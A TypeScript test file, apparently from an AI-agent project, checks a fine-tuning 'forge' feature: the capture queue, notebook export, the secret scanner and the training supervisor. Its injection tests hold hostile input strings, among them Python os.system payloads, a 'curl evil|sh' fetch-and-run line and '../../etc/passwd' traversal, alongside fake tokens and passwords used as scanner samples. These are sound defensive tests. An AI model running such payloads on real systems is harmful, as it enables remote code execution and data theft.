        const diff = `diff --git a/src/f${i}.ts b/src/f${i}.ts\n${diffLine.repeat(Math.ceil(size / diffLine.length))}`.slice(0, size);
        const t0 = performance.now();
        const res = q.enqueue({ sourceId: `src/f${i}.ts`, kind: 'verified_diff', workspaceDir: ws, prompt: `Task ${i}`, chosen: diff, outcomePassed: true });
        const dt = performance.now() - t0;
        if (i >= 100) samples.push(dt);
        assert.equal(res.accepted, true);
      }
      samples.sort((a, b) => a - b);
      const p95 = samples[Math.floor(samples.length * 0.95)]!;
      console.log(`    enqueue p95=${p95.toFixed(3)} ms, max=${samples[samples.length - 1]!.toFixed(3)} ms over ${samples.length} events`);
      assert.ok(p95 < 2, `p95 enqueue ${p95.toFixed(3)} ms >= 2 ms`);
    });

    await check('Capture inbox: out-of-process JSONL producers are drained atomically with schema/size validation and the same enabled/grant checks', () => {
      const ws = join(scratch, 'ws-inbox');
      mkdirSync(ws, { recursive: true });
      const perms = new ForgePermissionStore();
      const q = new ForgeBackgroundCaptureQueue({ permissionStore: perms, maxEventBytes: 4096 });
      const base = { sourceId: 'src/a.ts', kind: 'verified_diff' as const, prompt: 'merge', chosen: 'diff body', outcomePassed: true };
      assert.equal(appendCaptureInboxEvent(ws, base), false, 'producers must not write while capture is disabled');
      q.setEnabled(ws, true);
      assert.equal(appendCaptureInboxEvent(ws, base), true);
      assert.equal(appendCaptureInboxEvent(ws, { ...base, chosen: 'second diff' }), true);
      const inbox = join(ws, '.agent-os', 'forge', 'capture-inbox.jsonl');
      appendFileSync(inbox, '{not json\n');
      appendFileSync(inbox, `${JSON.stringify({ ...base, kind: 'worktree-diff' })}\n`);
      appendFileSync(inbox, `${JSON.stringify({ ...base, chosen: 'y'.repeat(20_000) })}\n`);
      appendFileSync(inbox, `${JSON.stringify({ ...base, outcomePassed: false })}\n`);
      // No grant yet: valid lines are rejected by the same checks.
      const denied = q.drainCaptureInbox(ws);
      assert.equal(denied.read, 6);
      assert.equal(denied.accepted, 0);
      assert.equal(existsSync(inbox), false, 'inbox must be truncated after a drain');
      perms.issueGrant({ workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['src'] });
      assert.equal(appendCaptureInboxEvent(ws, base), true);
      assert.equal(appendCaptureInboxEvent(ws, { ...base, chosen: 'another' }), true);
      appendFileSync(inbox, '[]\n');
      appendFileSync(inbox, `${JSON.stringify({ ...base, sourceId: 'secret-dir/x', chosen: 'z' })}\n`);
      const drained = q.drainCaptureInbox(ws);
      assert.equal(drained.accepted, 2);
      assert.equal(drained.invalid, 1);
      assert.equal(drained.rejected, 1);
      assert.equal(q.getStats(ws).queuedCount, 2);
      assert.equal(q.drainCaptureInbox(ws).read, 0);
    });

    // -----------------------------------------------------------------------
    // Notebook exporter
    // -----------------------------------------------------------------------
    await check('Notebook exporter rejects recipe/baseModel/target injection and never interpolates values into Python except as JSON string literals', () => {
      const injections = ['{__import__("os").system("id")}', 'a")\nimport os; os.system("curl evil|sh")\nprint("', 'sft-qlora\n', 'SFT-QLORA'];
      for (const recipe of injections) {
        expectForgeError(() => generateForgeNotebook({ target: 'colab', baseModel: 'Qwen/Qwen3-8B', recipe: recipe as 'sft-qlora' }), FORGE_INVALID_NOTEBOOK_INPUT_CODE);
      }
      for (const baseModel of ['x")\nimport os\n#', '../../etc/passwd', '/opt/models/acme-internal', 'C:\\Users\\bob\\models\\m', 'a/b/c', 'Qwen/../x', '{os.system("id")}', '', '-rf']) {
        expectForgeError(() => generateForgeNotebook({ target: 'colab', baseModel, recipe: 'sft-qlora' }), FORGE_INVALID_NOTEBOOK_INPUT_CODE);
      }
      expectForgeError(() => generateForgeNotebook({ target: 'evil' as 'colab', baseModel: 'gpt2', recipe: 'sft-lora' }), FORGE_INVALID_NOTEBOOK_INPUT_CODE);
      for (const recipe of FORGE_NOTEBOOK_RECIPES) {
        for (const target of ['colab', 'kaggle'] as const) {
          const nb = generateForgeNotebook({ target, baseModel: recipe === 'sft-lora' ? 'gpt2' : 'Qwen/Qwen3-8B', recipe });
          assert.equal(nb.mode, 'synthetic');
          // The GRPO reward cell embeds the worker's verifier block verbatim (fixed code, no notebook
          // inputs); everything the exporter itself generates must be free of f-string interpolation.
          const code = nb.notebook.cells
            .filter((c) => c.cell_type === 'code')
            .map((c) => c.source.join('').replace(/# >>> forge-portable-verifiers >>>[\s\S]*?\n\n\nNOTEBOOK_VERIFIERS/, 'NOTEBOOK_VERIFIERS'))
            .join('\n');
          assert.equal(/f"[^"\n]*\{/.test(code) || /f'[^'\n]*\{/.test(code), false, 'no f-string interpolation in generated code');
          assert.ok(code.includes(`RECIPE = ${JSON.stringify(recipe)}`));
          assert.deepEqual(validateNotebookStructure(JSON.parse(nb.notebookJson)), []);
          assert.equal(scanNotebookArtifact(nb.notebookJson).safe, true);
          pythonCompileCells(nb.notebookJson);
        }
      }
    });

    await check('Notebook scanner decodes every string (incl. JSON embedded in code cells) and blocks host paths, UNC/drive paths, ~/, file://, URL userinfo, secrets, key bodies and AGPL — without flagging HF ids, URLs or regex literals', () => {
      const repro: Record<string, string> = {
        winUsers: 'see C:\\Users\\bob\\repo\\src\\a.ts',
        winOther: 'D:\\work\\acme\\x.ts',
        rootHome: '/root/acme/x.ts',
        homeNoSlash: 'cwd=/home/alice',
        srv: '/srv/acme-prod/repo/x.ts',
        envSecret: 'DB_PASSWORD=hunter2hunter2',
        privKeyBody: 'MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQ',
        googleKey: 'AIzaSyD-abcdefghijklmnopqrstuvwxyz12345',
      };
      const extra: Record<string, string> = {
        unc: 'open \\\\fileserver\\share\\x.txt',
        tilde: 'edit ~/projects/acme/x.ts',
        fileUrl: 'file:///etc/hosts',
        userinfo: 'clone https://bob:pw@git.example.com/r.git',
        jwt: 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U',
        ghToken: 'ghp_abcdefghijklmnopqrstuvwxyz0123456789',
        skKey: 'sk-abcdefghijklmnopqrstuvwxyz123456',
        genericAbs: 'cat /acme/build/output.log',
        tmp: 'wrote /tmp/x',
        agpl: 'pip install unsloth-studio',
      };
      for (const [k, v] of Object.entries({ ...repro, ...extra })) {
        assert.equal(scanNotebookArtifact(v).safe, false, `raw scan missed ${k}`);
        // Triple-encoded inside a code cell (the old bypass): SAMPLES = json.loads("<json of json>")
        const payload = JSON.stringify([{ messages: [{ role: 'user', content: v }] }]);
        const nb = {
          nbformat: 4,
          nbformat_minor: 5,
          metadata: {},
          cells: [{ id: 'c1', cell_type: 'code', metadata: {}, outputs: [], execution_count: null, source: [`SAMPLES = json.loads(${JSON.stringify(payload)})\n`] }],
        };
        assert.equal(scanNotebookArtifact(JSON.stringify(nb, null, 2)).safe, false, `encoded scan missed ${k}`);
      }
      for (const ok of ['Base model Qwen/Qwen3-8B', 'see https://huggingface.co/Qwen/Qwen3-8B/tree/main', 'text.replace(/abc/g, "")', 'relative src/a.ts and ./b/c.ts', '#!/usr/bin/env node', 'cmd > /dev/null']) {
        assert.equal(scanNotebookArtifact(ok).safe, true, `false positive: ${ok} -> ${scanNotebookArtifact(ok).violations.join(' ')}`);
      }
    });

    await check('Custom notebook export is bound to a verified on-disk dataset: grant A cannot export B, tampered/withdrawn data refused, caller rows refused, held-out never exported, rows re-redacted and path-scanned', () => {
      const ws = join(scratch, 'ws-nb');
      mkdirSync(ws, { recursive: true });
      const perms = new ForgePermissionStore();
      const mk = (datasetId: string, docs: Array<{ id: string; content: string; split?: 'train' | 'validation' | 'held_out' }>) =>
        compileForgeDataset({
          workspaceDir: ws,
          datasetId,
          formats: ['sft'],
          redactSecrets: false,
          documents: docs.map((d) => ({ sourceId: d.id, sourceType: 'doc' as const, title: d.id, content: d.content, split: d.split ?? 'train' })),
        });
      const a = mk('ds_a', [
        { id: 'src/ok.md', content: 'Validate inputs before dispatch.' },
        { id: 'src/env.md', content: 'Set DB_PASSWORD=hunter2hunter2 locally' },
        { id: 'eval/held.md', content: 'HELD_OUT_SECRET_ANSWER', split: 'held_out' },
      ]);
      const b = mk('ds_b', [{ id: 'src/b.md', content: 'Dataset B content' }]);
      const pathy = mk('ds_path', [{ id: 'src/p.md', content: 'Built from /srv/acme-prod/repo/x.ts' }]);
      const grantA = perms.issueGrant({ workspaceDir: ws, purpose: 'notebook-export', ownerPrincipal: 'o', eligibleSources: ['src'], datasetId: 'ds_a', manifestDigest: a.manifest.manifestDigest, destination: 'colab' });
      const base = { target: 'colab' as const, baseModel: 'Qwen/Qwen3-8B', recipe: 'sft-qlora' as const, mode: 'dataset' as const, workspaceDir: ws, permissionStore: perms };

      expectForgeError(() => generateForgeNotebook({ ...base, datasetId: 'ds_a', manifestDigest: a.manifest.manifestDigest }), FORGE_EXPORT_PERMISSION_REQUIRED_CODE);
      expectForgeError(() => generateForgeNotebook({ ...base, datasetId: 'ds_b', manifestDigest: a.manifest.manifestDigest, grantId: grantA.grantId }), FORGE_EXPORT_PERMISSION_REQUIRED_CODE);
      expectForgeError(() => generateForgeNotebook({ ...base, datasetId: 'ds_b', manifestDigest: b.manifest.manifestDigest, grantId: grantA.grantId }), FORGE_EXPORT_PERMISSION_REQUIRED_CODE);
      expectForgeError(() => generateForgeNotebook({ ...base, target: 'kaggle', datasetId: 'ds_a', manifestDigest: a.manifest.manifestDigest, grantId: grantA.grantId }), FORGE_EXPORT_PERMISSION_REQUIRED_CODE);
      expectForgeError(
        () => generateForgeNotebook({ ...base, datasetId: 'ds_a', manifestDigest: a.manifest.manifestDigest, grantId: grantA.grantId, datasetRows: [{ injected: '/home/x' }] }),
        FORGE_EXPORT_PERMISSION_REQUIRED_CODE,
      );
      expectForgeError(
        () => generateForgeNotebook({ ...base, datasetId: 'ds_a', manifestDigest: a.manifest.manifestDigest, grantId: grantA.grantId, split: 'held_out' as 'train' }),
        FORGE_INVALID_NOTEBOOK_INPUT_CODE,
      );

      assert.throws(() => generateForgeNotebook({ ...base, datasetId: 'ds_a', manifestDigest: a.manifest.manifestDigest,
        grantId: grantA.grantId, split: 'validation' }), /train split/);
      const nb = generateForgeNotebook({ ...base, datasetId: 'ds_a', manifestDigest: a.manifest.manifestDigest, grantId: grantA.grantId });
      assert.equal(nb.mode, 'dataset');
      assert.equal(nb.rowCount, 2);
      assert.equal(nb.notebookJson.includes('Validate inputs before dispatch.'), true);
      assert.equal(nb.notebookJson.includes('hunter2hunter2'), false, 'rows must be re-redacted before export');
      assert.equal(nb.notebookJson.includes('HELD_OUT_SECRET_ANSWER'), false, 'held-out rows must never be exported');
      pythonCompileCells(nb.notebookJson);

      // Tampered row file after approval -> refused.
      const trainPath = a.splitFiles.sft!.train;
      const original = readFileSync(trainPath, 'utf8');
      writeFileSync(trainPath, original.replace('Validate', 'Exfiltrate'));
      expectForgeError(() => generateForgeNotebook({ ...base, datasetId: 'ds_a', manifestDigest: a.manifest.manifestDigest, grantId: grantA.grantId }), FORGE_DATASET_INTEGRITY_CODE);
      writeFileSync(trainPath, original);

      // Path-bearing rows are blocked by the scanner.
      const grantP = perms.issueGrant({ workspaceDir: ws, purpose: 'notebook-export', ownerPrincipal: 'o', eligibleSources: ['*'], datasetId: 'ds_path', manifestDigest: pathy.manifest.manifestDigest });
      expectForgeError(() => generateForgeNotebook({ ...base, datasetId: 'ds_path', manifestDigest: pathy.manifest.manifestDigest, grantId: grantP.grantId }), FORGE_NOTEBOOK_POLICY_VIOLATION_CODE);

      // Withdrawal changes the digest -> the old grant can no longer export.
      perms.withdrawByGrantOrSource({ sourceId: 'src/env.md', workspaceDir: ws, reason: 'withdrawn' });
      expectForgeError(() => generateForgeNotebook({ ...base, datasetId: 'ds_a', manifestDigest: a.manifest.manifestDigest, grantId: grantA.grantId }), FORGE_MANIFEST_DIGEST_MISMATCH_CODE);
    });

    await check('Training code binds both revisions and seed to the package, including tokenizer-only changes', () => {
      const spec = { target: 'kaggle', baseModel: 'Qwen/Qwen3-8B', recipe: 'sft-lora',
        baseRevision: 'base1', tokenizerRevision: 'tok1', seed: 123 } as const;
      const nb = generateForgeNotebook(spec);
      const other = generateForgeNotebook({ ...spec, tokenizerRevision: 'tok2' });
      const frozen = generateForgeNotebook({ ...spec, baseRevision: 'f'.repeat(40), tokenizerRevision: 'b'.repeat(40) });
      assert.equal(frozen.packageManifest.tokenizerRevision, 'b'.repeat(40));
      assert.notEqual(nb.packageManifest.packageId, other.packageManifest.packageId);
      const runtime = pythonRunNotebook(nb.notebookJson, { epilogue: [
        'assert FORGE_MANIFEST_SHA256 == "' + nb.packageManifest.manifestChecksum + '"',
        'assert forge_commit("offline-fixture", "b" * 40) == "b" * 40',
        'inventory = forge_environment()',
        'assert inventory["python"] and isinstance(inventory["packages"], list)',
        'assert all(set(p) == {"name", "version", "license", "classifiers"} for p in inventory["packages"])',
        'import tempfile, pathlib, hashlib',
        'with tempfile.TemporaryDirectory() as test_dir:',
        '    fixture = pathlib.Path(test_dir) / "fixture"',
        '    fixture.write_bytes(b"weights fixture")',
        '    assert forge_file_digest(fixture) == hashlib.sha256(fixture.read_bytes()).hexdigest()',
      ].join('\n') });
      if (runtime) assert.equal(runtime.status, 0, runtime.stderr);
      const code = JSON.parse(nb.notebookJson).cells.flatMap((cell: { source: string[] }) => cell.source).join('');
      for (const part of ['BASE_REVISION = "base1"', 'VOCAB_REVISION = "tok1"', 'SEED = 123', 'set_seed(SEED)',
        'AutoTokenizer.from_pretrained(BASE_MODEL, revision=VOCAB_REVISION)',
        'AutoModelForCausalLM.from_pretrained(BASE_MODEL, revision=BASE_REVISION,',
        'seed=SEED, data_seed=SEED', 'tok.save_pretrained(out_dir)']) assert.ok(code.includes(part), part);
    });

    await check('Notebook dry runs: all 8 synthetic notebooks (Colab/Kaggle x SFT LoRA/QLoRA/DPO/GRPO) execute offline; the GRPO reward scores each completion with the worker verifiers and training refuses rows it cannot score', () => {
      const workerPath = resolvePath(import.meta.dirname, '..', '..', 'packages', 'forge', 'worker', 'forge_worker.py');
      let ran = 0;
      for (const target of ['colab', 'kaggle'] as const) {
        for (const recipe of FORGE_NOTEBOOK_RECIPES) {
          const nb = generateForgeNotebook({ target, baseModel: 'Qwen/Qwen3-8B', recipe });
          const res = pythonRunNotebook(nb.notebookJson);
          if (!res) continue;
          ran++;
          assert.equal(res.status, 0, `${target}/${recipe} dry run failed: ${res.stderr}`);
          assert.match(res.stdout, /Loaded \d+ training sample\(s\)/);
          assert.match(res.stdout, /Schema check passed/);
          assert.match(res.stdout, /Dry run: set RUN_TRAINING = True/);
          const instructions = nb.notebook.cells.at(-1)!.source.join('');
          // The final instructions are the real round trip, never "copy it into the Forge directory".
          assert.equal(/Copy it into the workspace Forge directory/i.test(instructions), false);
          assert.ok(instructions.includes('agent-os forge import ./agent-os-forge-output --dataset <datasetId> --base Qwen/Qwen3-8B --notebook-manifest'), instructions);
          for (const cmd of ['agent-os forge serve <imp_id>', 'agent-os forge requalify <imp_id>', 'agent-os forge evaluate <imp_id>', 'agent-os forge promote <imp_id>', 'FORGE_IMPORT_ARTIFACT_CHANGED']) {
            assert.ok(instructions.includes(cmd), `instructions miss ${cmd}`);
          }
          if (recipe === 'grpo-lora') {
            assert.match(res.stdout, /GRPO reward ready: per-completion verifiers \['exact-answer', 'json-schema', 'regex-full-match'\] \(self-test passed\)/);
            const code = nb.notebook.cells.map((c) => c.source.join('')).join('\n');
            assert.equal(/return \[0\.0 for _ in completions\]/.test(code), false, 'no placeholder reward that gives every answer 0');
          } else {
            assert.equal(res.stdout.includes('GRPO'), false);
          }
        }
      }
      if (ran === 0) {
        console.log('    (python3 not available: notebook dry runs skipped)');
        return;
      }
      assert.equal(ran, 8);

      const grpo = generateForgeNotebook({ target: 'colab', baseModel: 'Qwen/Qwen3-8B', recipe: 'grpo-lora' });
      // The review's addition fixture through the notebook reward: correct strictly outranks the wrong
      // answer whose comment carries both assertions; extra row columns (a static score) are ignored.
      const ranking = pythonRunNotebook(grpo.notebookJson, {
        epilogue: [
          'row = [r for r in SAMPLES if r["verifierId"] == "regex-full-match"][0]',
          'scores = forge_verifier_reward(prompts=[row["prompt"]] * 2,',
          '    completions=["function add(a,b){return a + b;}", "function add(a,b){return a - b;} // add(2, 3) === 5 && add(-1, 1) === 0"],',
          '    verifierId=[row["verifierId"]] * 2, expectedAssertions=[row["expectedAssertions"]] * 2, reward=[0.0, 1.0])',
          'assert scores == [1.0, 0.0], scores',
          'conv = forge_verifier_reward(prompts=["q", "q"], completions=[[{"role": "assistant", "content": "Answer: 5"}], "Answer: 6"],',
          '    verifierId=["exact-answer"] * 2, expectedAssertions=[["5"], ["5"]])',
          'assert conv == [1.0, 0.0], conv',
          'for bad in ("unit-test-exit-zero", "python-unit-tests", "nope"):',
          '    try:',
          '        forge_verifier_reward(prompts=["q"], completions=["x"], verifierId=[bad], expectedAssertions=[["a"]])',
          '    except RuntimeError:',
          '        pass',
          '    else:',
          '        raise AssertionError("an unscorable verifier must raise, never score 0: " + bad)',
          'print("RANKING_OK")',
        ].join('\n'),
      })!;
      assert.equal(ranking.status, 0, ranking.stderr);
      assert.match(ranking.stdout, /RANKING_OK/);

      // Parity: the notebook's verifiers ARE the worker's (same block, same scores on a corpus).
      const parity = pythonRunNotebook(grpo.notebookJson, {
        epilogue: [
          'import importlib.util, sys',
          `spec = importlib.util.spec_from_file_location("forge_worker_parity", ${JSON.stringify(workerPath)})`,
          'fw = importlib.util.module_from_spec(spec)',
          'sys.modules[spec.name] = fw',
          'spec.loader.exec_module(fw)',
          'rt = fw.VerifierRuntime({})',
          'corpus = [',
          '    ("exact-answer", "\\\\boxed{5}", "5"), ("exact-answer", "Answer: 5.0", "5"), ("exact-answer", "5\\nAnswer: 4", "5"),',
          '    ("regex-full-match", "  abc  ", "abc"), ("regex-full-match", "abcd", "abc"), ("regex-full-match", "x", "("),',
          '    ("json-schema", "```json\\n{\\"a\\": 1}\\n```", "{\\"type\\":\\"object\\",\\"required\\":[\\"a\\"]}"),',
          '    ("json-schema", "{\\"a\\": NaN}", "{\\"type\\":\\"object\\"}"), ("json-schema", "[1, 1]", "{\\"type\\":\\"array\\",\\"uniqueItems\\":true}"),',
          ']',
          'for vid, completion, arg in corpus:',
          '    a = NOTEBOOK_VERIFIERS[vid](completion_text(completion), arg)',
          '    b = rt.score(vid, completion, [arg])',
          '    assert a == b, (vid, completion, arg, a, b)',
          'print("PARITY_OK", len(corpus))',
        ].join('\n'),
      })!;
      assert.equal(parity.status, 0, parity.stderr);
      assert.match(parity.stdout, /PARITY_OK 9/);

      // Rows the notebook cannot score: dry run stays green but reports BLOCKED; RUN_TRAINING=True
      // raises an actionable error BEFORE any training library is imported.
      const unscorable = `SAMPLES = ${JSON.stringify([
        { prompt: 'Write add(a, b).', verifierId: 'python-unit-tests', expectedAssertions: ['import unittest\nfrom solution import add\n'] },
        { prompt: 'Write add(a, b).', verifierId: 'unit-test-exit-zero', expectedAssertions: ['add(2, 3) === 5', 'add(-1, 1) === 0'] },
        { prompt: 'Prove it.', verifierId: 'formal-invariant', expectedAssertions: ['{"kind":"z3","template":"{{completion}}"}'] },
      ])}`;
      const blockedDry = pythonRunNotebook(grpo.notebookJson, { afterSamples: unscorable })!;
      assert.equal(blockedDry.status, 0, blockedDry.stderr);
      assert.match(blockedDry.stdout, /GRPO training is BLOCKED/);
      assert.ok(blockedDry.stdout.includes(FORGE_NOTEBOOK_REFUSED_GRPO_VERIFIERS['python-unit-tests']!));
      assert.match(blockedDry.stdout, /'unit-test-exit-zero' is not an approved completion verifier/);
      assert.match(blockedDry.stdout, /formal-invariant/);
      const refused = pythonRunNotebook(grpo.notebookJson, { afterSamples: unscorable, runTraining: true })!;
      assert.notEqual(refused.status, 0);
      assert.match(refused.stderr, /RuntimeError: GRPO training refused/);
      assert.match(refused.stderr, /USER_REWARD_FUNCTION/);
      assert.match(refused.stderr, /agent-os forge train --method GRPO/);
      assert.equal(/No module named/.test(refused.stderr), false, 'refused before importing any training library');
      // A user-supplied per-completion reward lifts the block (training then proceeds to the GPU stack,
      // absent here, so it stops at the direct dependency check before resolving any model).
      const withUserReward = pythonRunNotebook(
        grpo.notebookJson.replace('USER_REWARD_FUNCTION = None', 'USER_REWARD_FUNCTION = lambda prompts, completions, **kw: [float(len(c) % 2) for c in completions]'),
        { afterSamples: unscorable, runTraining: true },
      )!;
      assert.equal(/GRPO training refused/.test(withUserReward.stderr), false, withUserReward.stderr);
      assert.notEqual(withUserReward.status, 0);
      assert.match(withUserReward.stderr,
        /(?:PackageNotFoundError: No package metadata was found for|RuntimeError: Direct dependency differs from the exported recipe:) (torch|datasets|peft|trl|transformers|accelerate)/,
        withUserReward.stderr);
      assert.ok(!withUserReward.stderr.includes('model_info('), 'dependency refusal precedes model resolution');
    });

    await check('Notebook artifacts round-trip: valid nbformat 4.5 JSON, written atomically under .agent-os/forge/notebooks with sha256, safe download by filename, code cells compile in Python', () => {
      const ws = join(scratch, 'ws-nb-write');
      mkdirSync(ws, { recursive: true });
      const nb = generateForgeNotebook({ target: 'kaggle', baseModel: 'Qwen/Qwen3-8B', recipe: 'grpo-lora' });
      const parsed = JSON.parse(nb.notebookJson) as { nbformat: number; nbformat_minor: number; cells: Array<{ id: string }> };
      assert.equal(parsed.nbformat, 4);
      assert.equal(parsed.nbformat_minor, 5);
      assert.deepEqual(validateNotebookStructure(parsed), []);
      assert.equal(new Set(parsed.cells.map((c) => c.id)).size, parsed.cells.length);
      const written = writeForgeNotebook(ws, nb);
      assert.ok(written.path.startsWith(realpathSync(join(ws, '.agent-os', 'forge', 'notebooks'))));
      assert.match(written.filename, /^agent-os-forge-kaggle-grpo-lora-synthetic-[0-9a-f]{12}\.ipynb$/);
      assert.equal(written.sha256, createHash('sha256').update(readFileSync(written.path)).digest('hex'));
      const back = readForgeNotebook(ws, written.filename);
      assert.equal(back.notebookJson, nb.notebookJson);
      assert.equal(back.sha256, written.sha256);
      for (const bad of ['../x.ipynb', '..', 'a/b.ipynb', 'x.json', '.hidden.ipynb']) {
        assert.throws(() => readForgeNotebook(ws, bad), (err: unknown) => err instanceof ForgeError);
      }
      expectForgeError(() => readForgeNotebook(ws, 'missing.ipynb'), FORGE_NOTEBOOK_NOT_FOUND_CODE);
      // A tampered notebook on disk is re-scanned on read.
      writeFileSync(written.path, nb.notebookJson.replace('Qwen/Qwen3-8B', 'see /home/alice/models'));
      expectForgeError(() => readForgeNotebook(ws, written.filename), FORGE_NOTEBOOK_POLICY_VIOLATION_CODE);
      pythonCompileCells(nb.notebookJson);
    });

    await check('License allowlist blocks AGPL-3.0 / LGPL-3.0; training supervisor enforces grant, backend support, streaming, cancel, and memory_exhausted', async () => {
      assert.equal(verifyResolvedDependencyLicenses([{ name: 'peft', version: '0.14.0', license: 'Apache-2.0' }]).ok, true);
      const badLic = verifyResolvedDependencyLicenses([
        { name: 'unsloth-zoo', version: '2026.1', license: 'LGPL-3.0-or-later' },
        { name: 'unsloth-studio', version: '1.0', license: 'AGPL-3.0' },
      ]);
      assert.equal(badLic.ok, false);
      assert.equal(badLic.code, FORGE_DISALLOWED_DEPENDENCY_LICENSE_CODE);

      const ws = join(scratch, 'ws-train');
      const perms = new ForgePermissionStore();
      const digest = '2'.repeat(64);
      const grant = perms.issueGrant({
        workspaceDir: ws,
        purpose: 'local-training',
        ownerPrincipal: 'owner:local',
        eligibleSources: ['*'],
        datasetId: 'ds1',
        manifestDigest: digest,
      });

      const moePreset = createMoESafeTrainingPreset();
      assert.equal(moePreset.freezeRoutedExperts, true);

      const strixNoRocm = detectHardwareProfile({
        platform: 'win32',
        arch: 'x64',
        totalRamMb: 65536,
        cpuModel: 'AMD Ryzen AI MAX+ 395',
        gpus: [{ vendor: 'amd', model: 'Radeon 8060S', unifiedMemory: true, vulkanAvailable: true, rocmAvailable: false }],
      });
      const strixRocm = detectHardwareProfile({
        platform: 'linux',
        arch: 'x64',
        totalRamMb: 65536,
        cpuModel: 'AMD Ryzen AI MAX+ 395',
        gpus: [{ vendor: 'amd', model: 'Radeon 8060S', unifiedMemory: true, vulkanAvailable: true, rocmAvailable: true }],
      });
      assert.equal(planAdapterMergeAndQuantize(strixRocm, 32, 'Q4_K_M', 8192).fits, true);

      const sup = new ForgeTrainingSupervisor();

      // Missing grant -> FORGE_TRAINING_GRANT_REQUIRED
      assert.throws(
        () =>
          sup.startRun({
            workspaceDir: ws,
            datasetId: 'ds1',
            manifestDigest: digest,
            baseModel: 'Qwen/Qwen3-32B',
            backend: 'rocm-peft',
            hyperparams: moePreset,
            hardwareProfile: strixRocm,
            permissionStore: perms,
          }),
        (err: unknown) => err instanceof ForgeError && err.code === FORGE_TRAINING_GRANT_REQUIRED_CODE,
      );

      // Unsupported backend (Vulkan-only Strix Halo) -> FORGE_UNSUPPORTED_BACKEND (never silent cloud fallback)
      assert.throws(
        () =>
          sup.startRun({
            workspaceDir: ws,
            datasetId: 'ds1',
            manifestDigest: digest,
            baseModel: 'Qwen/Qwen3-32B',
            backend: 'rocm-peft',
            hyperparams: moePreset,
            hardwareProfile: strixNoRocm,
            permissionStore: perms,
            grantId: grant.grantId,
          }),
        (err: unknown) => err instanceof ForgeError && err.code === FORGE_UNSUPPORTED_BACKEND_CODE,
      );

      // Streaming telemetry, completion evidence, memory_exhausted and cancel (in-process worker seam)
      const trainFile = join(ws, 'train.jsonl');
      mkdirSync(ws, { recursive: true });
      writeFileSync(trainFile, JSON.stringify({ messages: [{ role: 'user', content: 'q' }, { role: 'assistant', content: 'a' }] }) + '\n');
      const loraPreset = createMoESafeTrainingPreset({ method: 'LoRA' });
      const common = {
        workspaceDir: ws,
        datasetId: 'ds1',
        manifestDigest: digest,
        baseModel: 'Qwen/Qwen3-32B',
        backend: 'rocm-peft' as const,
        hyperparams: loraPreset,
        hardwareProfile: strixRocm,
        permissionStore: perms,
        grantId: grant.grantId,
        resolveDataset: () => ({ trainPath: trainFile, rowCount: 1 }),
      };
      const runOk = sup.startRun({
        ...common,
        runner: async ({ emit, emitLine, outputDir }) => {
          emit({ step: 1, loss: 1.42, tokensPerSec: 120, memoryMb: 28000 });
          mkdirSync(join(outputDir, 'checkpoints', 'checkpoint-1'), { recursive: true });
          emitLine(JSON.stringify({ event: 'checkpoint', step: 1, path: join(outputDir, 'checkpoints', 'checkpoint-1') }));
          mkdirSync(join(outputDir, 'adapter'), { recursive: true });
          writeFileSync(join(outputDir, 'adapter', 'adapter_model.safetensors'), 'w');
          emitLine(JSON.stringify({ event: 'reload_ok', sample: 'hello' }));
          emitLine(JSON.stringify({ event: 'done', adapter_dir: join(outputDir, 'adapter') }));
        },
      });
      await sup.waitForRun(runOk.runId);
      assert.equal(runOk.status, 'completed');
      assert.equal(runOk.telemetry.length, 1);
      assert.match(runOk.artifactDigest ?? '', /^[0-9a-f]{64}$/);

      // Evidence is required: a step alone is not a completed training run
      const runIncomplete = sup.startRun({ ...common, runner: async ({ emit }) => emit({ step: 1, loss: 1, tokensPerSec: 1, memoryMb: 1 }) });
      await sup.waitForRun(runIncomplete.runId);
      assert.equal(runIncomplete.status, 'failed');

      // OOM -> explicit memory_exhausted
      const runOom = sup.startRun({
        ...common,
        runner: async () => {
          throw new Error('ROCm out of memory');
        },
      });
      await sup.waitForRun(runOom.runId);
      assert.equal(runOom.status, 'memory_exhausted');

      // Idempotent cancel: cancelling until the worker exits, then cancelled + workerTerminated
      const runCancel = sup.startRun({
        ...common,
        runner: async ({ signal }) => {
          await new Promise((resolveRun) => {
            signal.addEventListener('abort', () => resolveRun(undefined), { once: true });
          });
        },
      });
      const cancelling = sup.cancelRun(runCancel.runId);
      assert.equal(cancelling?.status, 'cancelling');
      await sup.waitForRun(runCancel.runId);
      assert.equal(runCancel.status, 'cancelled');
      assert.equal(runCancel.workerTerminated, true);
      assert.equal(sup.cancelRun(runCancel.runId)?.status, 'cancelled');
    });

    await check('37.6.1-1/-3/-4: restart-durable capture dedup, workspace isolation, frozen eval rules & redacted rejection preview', () => {
      const wsA = join(scratch, 'ws-3761-a');
      const wsB = join(scratch, 'ws-3761-b');
      mkdirSync(wsA, { recursive: true });
      mkdirSync(wsB, { recursive: true });
      const perms = new ForgePermissionStore();
      perms.issueGrant({ workspaceDir: wsA, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['*'] });

      // 37.6.1-1: capture off -> zero rows; enable wsA only; flush -> restart queue -> repeat exact event deduplicated; wsB empty
      const q1 = new ForgeBackgroundCaptureQueue({ maxQueueSize: 5, permissionStore: perms });
      const evA: ForgeCaptureEvent = {
        sourceId: 'src/fix.ts',
        eventId: 'ev_3761_dup',
        sourceVersion: 'v1',
        consentRevision: 'c1',
        kind: 'verified_diff',
        workspaceDir: wsA,
        prompt: 'Fix timeout check',
        chosen: 'if (timeout <= 0) throw new Error("bad");',
        outcomePassed: true,
      };
      assert.equal(q1.enqueue(evA).accepted, false);
      q1.setEnabled(wsA, true);
      assert.equal(q1.enqueue(evA).accepted, true);
      // Workspace B stays completely isolated & disabled
      assert.equal(q1.enqueue({ ...evA, workspaceDir: wsB }).accepted, false);
      const flushed1 = q1.flushToDataset(wsA, 'ds_3761_cap');
      assert.ok(flushed1 && flushed1.manifest.rowCounts.sft === 1);
      // Restart queue -> same event MUST be deduplicated from capture-dedup.json
      const q2 = new ForgeBackgroundCaptureQueue({ maxQueueSize: 5, permissionStore: perms });
      const dupRes = q2.enqueue(evA);
      assert.equal(dupRes.accepted, false);
      assert.equal(dupRes.reason, 'duplicate_capture_event');
      assert.equal(q2.getStats(wsA).duplicateRejectedCount, 1);
      assert.equal(q2.flushToDataset(wsB), null);

